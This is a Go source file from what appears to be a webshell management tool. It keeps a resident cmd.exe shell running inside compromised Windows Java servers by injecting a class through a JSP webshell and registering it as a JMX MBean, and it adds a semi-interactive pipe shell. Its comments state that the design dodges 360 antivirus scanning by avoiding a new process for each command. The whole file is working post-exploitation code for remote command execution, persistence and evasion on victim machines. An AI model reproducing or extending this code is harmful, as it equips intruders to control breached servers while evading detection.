package engine

import (
	"context"
	"encoding/hex"
	"errors"
	"fmt"
	"log/slog"
	"strconv"
	"strings"
	"sync"
	"time"
	"unicode/utf8"

	"aspartame/internal/engine/command"
	"aspartame/internal/engine/connection"
	"aspartame/internal/engine/jpsexec"
	"aspartame/internal/engine/shell"
	"aspartame/internal/httpx"
	"aspartame/internal/model"
)

// JSP 常驻 Shell（JMX 版）：
//
// 不改目标 JSP 壳。第一次请求下发预编译的 AsShellMgr.class（和 AsCmd 一样走
// defineClass + call()），它把自己注册到目标 JVM 的 Platform MBeanServer；
// 后续请求只下发约 1.5KB 的 AsShellCall.class，通过 JMX 调用同一个管理器。
// 管理器里保持一个 cmd.exe /K 和 session map，因此不再每条命令 CreateProcess。
//
// 目标端 360 只会在第一次创建 cmd.exe 时扫描；之后 cmd 内建命令约几毫秒，
// whoami/hostname 由 JVM 直接返回。外部 exe（ping/tasklist/systeminfo）仍会创建进程。
//
// 兼容/回退：class 下发失败、JMX 被禁用、或目标非 Windows 时，命令未执行，
// 自动回退到原有的一次性 cmd /c 路径；传输层错误/超时可能已执行，不回退。

type aspsKind int

const (
	aspsOK aspsKind = iota
	aspsTimeout
	aspsEOF
	aspsIO
	aspsUnsupported
	aspsStart
	aspsBusy
	aspsBadReq
	aspsJMX
	aspsNoMgr
)

type jspCardState struct {
	mu       sync.Mutex
	jmxUntil time.Time
	lastUsed time.Time
}

type jspKeyState struct {
	mu       sync.Mutex
	lastUsed time.Time
}

type jspShellRunner struct {
	disp  *shell.Dispatcher
	mu    sync.Mutex
	cards map[string]*jspCardState
	keys  map[string]*jspKeyState
}

func newJSPShellRunner(disp *shell.Dispatcher) *jspShellRunner {
	return &jspShellRunner{
		disp:  disp,
		cards: map[string]*jspCardState{},
		keys:  map[string]*jspKeyState{},
	}
}

func jspCardKey(card *model.Card) string {
	return card.Name + "\x00" + card.URL
}

func jspKeyKey(card *model.Card, key string) string {
	return jspCardKey(card) + "\x00" + key
}

func (r *jspShellRunner) cardState(card *model.Card) *jspCardState {
	now := time.Now()
	k := jspCardKey(card)
	r.mu.Lock()
	defer r.mu.Unlock()
	s := r.cards[k]
	if s == nil {
		s = &jspCardState{lastUsed: now}
		r.cards[k] = s
	}
	s.lastUsed = now
	if len(r.cards) > 256 {
		cut := now.Add(-2 * time.Hour)
		for ck, cv := range r.cards {
			if cv.lastUsed.Before(cut) {
				delete(r.cards, ck)
			}
		}
	}
	return s
}

func (r *jspShellRunner) keyState(card *model.Card, key string) *jspKeyState {
	now := time.Now()
	k := jspKeyKey(card, key)
	r.mu.Lock()
	defer r.mu.Unlock()
	s := r.keys[k]
	if s == nil {
		s = &jspKeyState{lastUsed: now}
		r.keys[k] = s
	}
	s.lastUsed = now
	if len(r.keys) > 256 {
		cut := now.Add(-2 * time.Hour)
		for kk, kv := range r.keys {
			if kv.lastUsed.Before(cut) {
				delete(r.keys, kk)
			}
		}
	}
	return s
}

// jspPersistEligible 判断一次执行是否走 JSP 常驻 Shell。
// 只有终端链路（context 带 JSP key）的 JSP EVAL / Windows 普通命令才启用。
func (e *Engine) jspPersistEligible(ctx context.Context, card *model.Card, cmd string, opts ExecOptions) (string, bool) {
	if e == nil || e.jspShell == nil || card == nil {
		return "", false
	}
	key, ok := shell.JSPKeyFrom(ctx)
	if !ok {
		return "", false
	}
	if !strings.EqualFold(strings.TrimSpace(card.Type), "JSP") {
		return "", false
	}
	enc := strings.TrimSpace(card.Encryptor)
	if !strings.EqualFold(enc, "EVAL") && !strings.EqualFold(enc, "none_eval") {
		return "", false
	}
	if !connection.DetectOS(card).IsWindows() {
		return "", false
	}
	if opts.RawPayload != "" || opts.SkipTranslate || opts.Timeout < 5*time.Second {
		return "", false
	}
	if len(cmd) > 16384 || strings.ContainsAny(cmd, "\r\n") {
		return "", false
	}
	if command.IsWindowsDetached(cmd) {
		return "", false
	}
	return key, true
}

func (e *Engine) jspPersistExec(ctx context.Context, card *model.Card, cmd string, opts ExecOptions) (*shell.Response, bool) {
	key, ok := e.jspPersistEligible(ctx, card, cmd, opts)
	if !ok {
		return nil, false
	}
	return e.jspShell.Exec(ctx, card, key, cmd, opts.Timeout)
}

func (r *jspShellRunner) Exec(ctx context.Context, card *model.Card, key, cmd string, timeout time.Duration) (*shell.Response, bool) {
	if r == nil || r.disp == nil || card == nil {
		return nil, false
	}
	ks := r.keyState(card, key)
	ks.mu.Lock()
	defer ks.mu.Unlock()
	ks.lastUsed = time.Now()

	cs := r.cardState(card)
	cs.mu.Lock()
	if time.Now().Before(cs.jmxUntil) {
		cs.mu.Unlock()
		return nil, false
	}
	cs.mu.Unlock()

	jspTimeout := timeout - time.Second
	if jspTimeout < 3*time.Second {
		jspTimeout = 3 * time.Second
	}
	if jspTimeout > 120*time.Second {
		jspTimeout = 120 * time.Second
	}
	httpTimeout := jspTimeout + 5*time.Second
	charset := persistCharset(card)
	args := []string{
		jpsexec.PersistMagic, jpsexec.PersistExec, key, cmd,
		strconv.Itoa(int(jspTimeout / time.Millisecond)), charset,
	}
	// 默认只发 ~1.5KB 的 JMX 调用入口；只有目标 JVM 里还没有 MBean 时才补发管理器。
	payload := jpsexec.PersistCallPayload(args...)

	start := time.Now()
	resp := r.disp.Execute(ctx, card, payload, httpTimeout)
	elapsed := time.Since(start)
	if resp == nil {
		return &shell.Response{Status: 0, OK: false, Err: errors.New("持久 Shell 空响应")}, true
	}
	if resp.Err != nil {
		slog.Debug("jsp shell: 传输失败，不回退", "card", card.Name,
			"elapsed", elapsed.Round(time.Millisecond), "err", resp.Err)
		return &shell.Response{Status: resp.Status, OK: false, Err: resp.Err, Headers: resp.Headers}, true
	}

	text := strings.TrimSpace(resp.Body)
	if !strings.HasPrefix(text, "ASPS:") {
		// class 未能 defineClass/执行（JSP 500、异常容器等）：命令没有执行，
		// 可以安全回退到一次性的 cmd /c。
		slog.Debug("jsp shell: 调用入口未执行，回退一次性", "card", card.Name,
			"elapsed", elapsed.Round(time.Millisecond), "body", httpx.Clip(text, 120))
		return nil, false
	}
	kind, reason, raw, ok := parseASPS(text)
	if !ok {
		return &shell.Response{Status: resp.Status, OK: false, Err: errors.New("持久 Shell 响应格式非法")}, true
	}

	switch kind {
	case aspsNoMgr:
		// 目标 JVM 重启/首次使用：MBean 不存在，补发管理器（注册并执行当前命令）。
		slog.Debug("jsp shell: MBean 不存在，下发管理器", "card", card.Name)
		resp2 := r.disp.Execute(ctx, card, jpsexec.PersistMgrPayload(args...), httpTimeout)
		if resp2 == nil {
			return &shell.Response{Status: 0, OK: false, Err: errors.New("持久 Shell 空响应")}, true
		}
		if resp2.Err != nil {
			return &shell.Response{Status: resp2.Status, OK: false, Err: resp2.Err, Headers: resp2.Headers}, true
		}
		text2 := strings.TrimSpace(resp2.Body)
		if !strings.HasPrefix(text2, "ASPS:") {
			return nil, false
		}
		kind2, reason2, raw2, ok2 := parseASPS(text2)
		if !ok2 {
			return &shell.Response{Status: resp2.Status, OK: false, Err: errors.New("持久 Shell 响应格式非法")}, true
		}
		if kind2 == aspsJMX {
			// 注册失败：命令未执行，可安全回退；10 分钟内不再尝试 JMX。
			cs.mu.Lock()
			cs.jmxUntil = time.Now().Add(10 * time.Minute)
			cs.mu.Unlock()
			return nil, false
		}
		if kind2 == aspsUnsupported {
			return nil, false
		}
		if kind2 == aspsStart {
			return nil, false
		}
		return r.handleASPS(card, kind2, reason2, raw2, charset, resp2.Status, resp2.Headers, time.Since(start), cmd)

	case aspsJMX:
		// 调用入口的 JMX 调用失败；命令可能未执行，但不自动回退以避免重复执行。
		return &shell.Response{Status: resp.Status, OK: false,
			Err: fmt.Errorf("持久 Shell JMX 调用失败: %s", reason)}, true

	case aspsUnsupported:
		return nil, false

	case aspsStart:
		// MBean 已存在，但 shell 启动失败；命令未写入，回退一次性，下一条重试启动。
		slog.Debug("jsp shell: Shell 启动失败，回退一次性", "card", card.Name,
			"fallbackReason", "start:"+reason, "elapsed", elapsed.Round(time.Millisecond))
		return nil, false

	case aspsBusy:
		return &shell.Response{Status: resp.Status, OK: false,
			Err: errors.New("持久 Shell 忙（上一条命令尚未结束）")}, true

	case aspsBadReq:
		return &shell.Response{Status: resp.Status, OK: false,
			Err: fmt.Errorf("持久 Shell 参数错误: %s", reason)}, true
	}

	return r.handleASPS(card, kind, reason, raw, charset, resp.Status, resp.Headers, elapsed, cmd)
}

func (r *jspShellRunner) Close(ctx context.Context, card *model.Card, key string, timeout time.Duration) {
	if r == nil || r.disp == nil || card == nil {
		return
	}
	if timeout <= 0 || timeout > 15*time.Second {
		timeout = 15 * time.Second
	}
	args := []string{jpsexec.PersistMagic, jpsexec.PersistClose, key}
	_ = r.disp.Execute(ctx, card, jpsexec.PersistCallPayload(args...), timeout)
	r.mu.Lock()
	delete(r.keys, jspKeyKey(card, key))
	r.mu.Unlock()
}

func (r *jspShellRunner) handleASPS(card *model.Card, kind aspsKind, reason string, raw []byte,
	charset string, status int, headers map[string]string, elapsed time.Duration, cmd string) (*shell.Response, bool) {
	txt := decodePersistOutput(raw, charset)
	switch kind {
	case aspsOK:
		slog.Debug("jsp shell: 执行成功", "card", card.Name, "mode", "jsp-persist",
			"transport", "jmx", "cmd", cmd, "elapsed", elapsed.Round(time.Millisecond), "respBytes", len(raw))
		return &shell.Response{Status: status, OK: true, Body: strings.TrimSpace(txt), RawBody: txt, Headers: headers}, true
	case aspsTimeout:
		slog.Debug("jsp shell: 执行超时", "card", card.Name, "cmd", cmd,
			"elapsed", elapsed.Round(time.Millisecond), "respBytes", len(raw))
		return &shell.Response{Status: 0, OK: false, Body: strings.TrimSpace(txt), RawBody: txt, Headers: headers,
			Err: errors.New("命令执行超时（持久 Shell 已重置）")}, true
	case aspsEOF:
		slog.Debug("jsp shell: Shell 提前退出", "card", card.Name, "cmd", cmd,
			"elapsed", elapsed.Round(time.Millisecond), "respBytes", len(raw))
		return &shell.Response{Status: 0, OK: false, Body: strings.TrimSpace(txt), RawBody: txt, Headers: headers,
			Err: errors.New("持久 Shell 已退出（命令可能未完成）")}, true
	case aspsIO:
		slog.Debug("jsp shell: I/O 异常", "card", card.Name, "cmd", cmd,
			"elapsed", elapsed.Round(time.Millisecond), "reason", reason, "respBytes", len(raw))
		return &shell.Response{Status: 0, OK: false, Body: strings.TrimSpace(txt), RawBody: txt, Headers: headers,
			Err: fmt.Errorf("持久 Shell I/O 异常: %s", reason)}, true
	}
	return &shell.Response{Status: status, OK: false, Err: errors.New("持久 Shell 未知响应")}, true
}

func parseASPS(s string) (aspsKind, string, []byte, bool) {
	rest := strings.TrimPrefix(s, "ASPS:")
	decodeHex := func(v string) ([]byte, bool) {
		b, err := hex.DecodeString(v)
		if err != nil {
			return nil, false
		}
		return b, true
	}
	switch {
	case strings.HasPrefix(rest, "OK:"):
		b, ok := decodeHex(rest[len("OK:"):])
		if !ok {
			return 0, "", nil, false
		}
		return aspsOK, "", b, true
	case strings.HasPrefix(rest, "TIMEOUT:"):
		b, ok := decodeHex(rest[len("TIMEOUT:"):])
		if !ok {
			return 0, "", nil, false
		}
		return aspsTimeout, "", b, true
	case rest == "ERR:UNSUPPORTED":
		return aspsUnsupported, "", nil, true
	case rest == "ERR:NOMGR":
		return aspsNoMgr, "", nil, true
	case strings.HasPrefix(rest, "ERR:JMX:"):
		return aspsJMX, rest[len("ERR:JMX:"):], nil, true
	case strings.HasPrefix(rest, "ERR:START:"):
		return aspsStart, rest[len("ERR:START:"):], nil, true
	case rest == "ERR:BUSY":
		return aspsBusy, "", nil, true
	case strings.HasPrefix(rest, "ERR:BADREQ:"):
		return aspsBadReq, rest[len("ERR:BADREQ:"):], nil, true
	case strings.HasPrefix(rest, "ERR:EOF:"):
		b, ok := decodeHex(rest[len("ERR:EOF:"):])
		if !ok {
			return 0, "", nil, false
		}
		return aspsEOF, "", b, true
	case strings.HasPrefix(rest, "ERR:IO:"):
		body := rest[len("ERR:IO:"):]
		code := body
		var b []byte
		if i := strings.IndexByte(body, ':'); i >= 0 {
			code = body[:i]
			var ok bool
			b, ok = decodeHex(body[i+1:])
			if !ok {
				return 0, "", nil, false
			}
		}
		return aspsIO, code, b, true
	default:
		return 0, "", nil, false
	}
}

func persistCharset(card *model.Card) string {
	if card == nil {
		return "GBK"
	}
	cs := strings.TrimSpace(card.Charset)
	switch strings.ToLower(cs) {
	case "", "utf-8", "utf8", "ascii":
		return "GBK"
	default:
		return cs
	}
}

func decodePersistOutput(raw []byte, charset string) string {
	if len(raw) == 0 {
		return ""
	}
	if utf8.Valid(raw) {
		return string(raw)
	}
	return httpx.DecodeBytes(raw, charset, "")
}

// PipeCharset 返回半交互管道输入命令的编码（Windows 默认 GBK）。
func (e *Engine) PipeCharset(card *model.Card) string { return persistCharset(card) }

// pipeEligible 是所有 JSP 管道操作（Start/Read/Input/Close）的共同前置条件。
// 非 JSP/非 Windows 卡片必须在这里拒绝，否则 Close 也会把 ASEX 字节发给
// PHP/ASP 壳，表现为一串无意义请求和“管道响应无法识别”。
func (e *Engine) pipeEligible(card *model.Card) error {
	if e == nil || e.jspShell == nil || card == nil {
		return errors.New("引擎未初始化")
	}
	if !strings.EqualFold(strings.TrimSpace(card.Type), "JSP") ||
		!connection.DetectOS(card).IsWindows() {
		return errors.New("管道半交互目前仅支持 Windows JSP 卡片")
	}
	return nil
}

// PipeStart 启动一个半交互管道 shell（无 PTY；基于常驻 cmd 的 stdin/stdout）。
// 首次使用管理器 class（含版本升级），之后读写只用 1.5KB 调用入口。
func (e *Engine) PipeStart(ctx context.Context, card *model.Card, key string) ([]byte, error) {
	if err := e.pipeEligible(card); err != nil {
		return nil, err
	}
	return e.jspShell.pipeCall(ctx, card, key, "streamStart", nil, true, 15*time.Second)
}

// PipeRead 读取管道新增输出（waitMs 为目标端等待时间，0~2000）。
func (e *Engine) PipeRead(ctx context.Context, card *model.Card, key string, waitMs int) ([]byte, error) {
	if err := e.pipeEligible(card); err != nil {
		return nil, err
	}
	if waitMs < 0 {
		waitMs = 0
	}
	if waitMs > 2000 {
		waitMs = 2000
	}
	return e.jspShell.pipeCall(ctx, card, key, "streamRead", []string{strconv.Itoa(waitMs)}, false, time.Duration(waitMs)*time.Millisecond+5*time.Second)
}

// PipeInput 向管道写入原始字节（调用方负责目标编码）。
func (e *Engine) PipeInput(ctx context.Context, card *model.Card, key string, data []byte) error {
	if err := e.pipeEligible(card); err != nil {
		return err
	}
	_, err := e.jspShell.pipeCall(ctx, card, key, "streamIn", []string{hex.EncodeToString(data)}, false, 10*time.Second)
	return err
}

// PipeClose 关闭管道 shell。
func (e *Engine) PipeClose(ctx context.Context, card *model.Card, key string) error {
	if err := e.pipeEligible(card); err != nil {
		return err
	}
	_, err := e.jspShell.pipeCall(ctx, card, key, "streamClose", nil, false, 10*time.Second)
	return err
}

func (r *jspShellRunner) pipeCall(ctx context.Context, card *model.Card, key, op string, extra []string, useMgr bool, timeout time.Duration) ([]byte, error) {
	if r == nil || r.disp == nil || card == nil {
		return nil, errors.New("引擎未初始化")
	}
	cs := r.cardState(card)
	cs.mu.Lock()
	if time.Now().Before(cs.jmxUntil) {
		cs.mu.Unlock()
		return nil, errors.New("JMX 不可用")
	}
	cs.mu.Unlock()

	if timeout <= 0 {
		timeout = 10 * time.Second
	}
	httpTimeout := timeout + 3*time.Second
	args := []string{jpsexec.PersistMagic, op, key}
	args = append(args, extra...)
	payload := jpsexec.PersistCallPayload(args...)
	if useMgr {
		payload = jpsexec.PersistMgrPayload(args...)
	}
	resp := r.disp.Execute(ctx, card, payload, httpTimeout)
	if resp == nil {
		return nil, errors.New("管道空响应")
	}
	if resp.Err != nil {
		return nil, resp.Err
	}
	text := strings.TrimSpace(resp.Body)
	if !strings.HasPrefix(text, "ASPS:") {
		return nil, errors.New("管道响应无法识别")
	}
	kind, reason, raw, ok := parseASPS(text)
	if !ok {
		return nil, errors.New("管道响应格式非法")
	}
	switch kind {
	case aspsOK:
		return raw, nil
	case aspsNoMgr:
		return nil, errors.New("管道 MBean 不存在（目标 JVM 可能已重启）")
	case aspsJMX:
		if useMgr {
			cs.mu.Lock()
			cs.jmxUntil = time.Now().Add(10 * time.Minute)
			cs.mu.Unlock()
		}
		return nil, fmt.Errorf("管道 JMX 失败: %s", reason)
	case aspsStart:
		return nil, fmt.Errorf("管道 shell 启动失败: %s", reason)
	case aspsUnsupported:
		return nil, errors.New("目标不支持管道半交互")
	case aspsBusy:
		return nil, errors.New("管道忙")
	case aspsBadReq:
		return nil, fmt.Errorf("管道参数错误: %s", reason)
	default:
		if reason != "" {
			return nil, fmt.Errorf("管道错误: %s", reason)
		}
		return nil, errors.New("管道执行失败")
	}
}
